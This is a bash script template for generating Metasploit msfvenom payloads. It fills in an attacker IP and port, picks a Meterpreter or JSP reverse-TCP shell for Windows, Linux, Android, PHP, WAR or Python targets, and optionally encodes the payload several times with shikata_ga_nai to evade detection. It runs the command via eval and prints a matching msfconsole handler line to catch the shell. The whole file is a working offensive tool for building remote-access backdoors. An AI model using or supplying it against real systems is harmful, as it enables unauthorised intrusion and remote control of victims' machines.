#!/bin/bash
# MSFVenom Payload Generator Template
# Usage: ./msfvenom_template.sh
#
# FILL IN THE FOLLOWING PLACEHOLDERS:

LHOST="{{LHOST}}"                   # Your IP address (attacker machine)
LPORT="{{LPORT}}"                   # Your listening port (e.g., 4444)
PAYLOAD_TYPE="{{PAYLOAD_TYPE}}"     # Payload: windows, linux, android, php, jsp, war, python
FORMAT="{{FORMAT}}"                 # Output format: exe, elf, apk, raw, php, jsp, war, py
OUTPUT_FILE="{{OUTPUT_FILE}}"       # Output file name (e.g., payload.exe)
ENCODER="{{ENCODER}}"               # Encoder (optional): x86/shikata_ga_nai, x64/xor, etc.
ITERATIONS="{{ITERATIONS}}"         # Encoding iterations (e.g., 5)

echo "[+] MSFVenom Payload Generator"
echo "[+] LHOST: $LHOST"
echo "[+] LPORT: $LPORT"
echo "[+] Type: $PAYLOAD_TYPE"
echo "[+] Format: $FORMAT"
echo ""

# Select payload based on type
case $PAYLOAD_TYPE in
    "windows")
        PAYLOAD="windows/meterpreter/reverse_tcp"
        ;;
    "windows_x64")
        PAYLOAD="windows/x64/meterpreter/reverse_tcp"
        ;;
    "linux")
        PAYLOAD="linux/x86/meterpreter/reverse_tcp"
        ;;
    "linux_x64")
        PAYLOAD="linux/x64/meterpreter/reverse_tcp"
        ;;
    "android")
        PAYLOAD="android/meterpreter/reverse_tcp"
        ;;
    "php")
        PAYLOAD="php/meterpreter/reverse_tcp"
        ;;
    "jsp")
        PAYLOAD="java/jsp_shell_reverse_tcp"
        ;;
    "war")
        PAYLOAD="java/meterpreter/reverse_tcp"
        ;;
    "python")
        PAYLOAD="python/meterpreter/reverse_tcp"
        ;;
    *)
        echo "[!] Unknown payload type"
        exit 1
        ;;
esac

# Build msfvenom command
CMD="msfvenom -p $PAYLOAD LHOST=$LHOST LPORT=$LPORT -f $FORMAT -o $OUTPUT_FILE"

# Add encoder if specified
if [ ! -z "$ENCODER" ] && [ "$ENCODER" != "{{ENCODER}}" ]; then
    CMD="$CMD -e $ENCODER"
fi

# Add iterations if specified
if [ ! -z "$ITERATIONS" ] && [ "$ITERATIONS" != "{{ITERATIONS}}" ]; then
    CMD="$CMD -i $ITERATIONS"
fi

echo "[+] Generating payload..."
echo "[+] Command: $CMD"
echo ""

# Execute msfvenom
eval $CMD

if [ $? -eq 0 ]; then
    echo ""
    echo "[+] Payload generated successfully: $OUTPUT_FILE"
    ls -lh "$OUTPUT_FILE"
    echo ""
    echo "[+] Set up your listener with:"
    echo "msfconsole -q -x \"use exploit/multi/handler; set PAYLOAD $PAYLOAD; set LHOST $LHOST; set LPORT $LPORT; exploit\""
else
    echo "[!] Payload generation failed"
    exit 1
fi

# Common msfvenom options:
# -p, --payload       Payload to use
# -l, --list          List all payloads/formats/encoders
# -f, --format        Output format (exe, elf, raw, etc.)
# -e, --encoder       Encoder to use
# -i, --iterations    Number of encoding iterations
# -o, --out           Output file
# -b, --bad-chars     Characters to avoid (e.g., '\x00\x0a')
# -a, --arch          Target architecture (x86, x64)
# --platform          Target platform (windows, linux, etc.)
# -s, --space         Maximum payload size
# -n, --nopsled       Prepend a nopsled of [length] size

# Example usage:
# LHOST="10.10.14.5"
# LPORT="4444"
# PAYLOAD_TYPE="windows"
# FORMAT="exe"
# OUTPUT_FILE="payload.exe"
# ENCODER="x86/shikata_ga_nai"
# ITERATIONS="5"
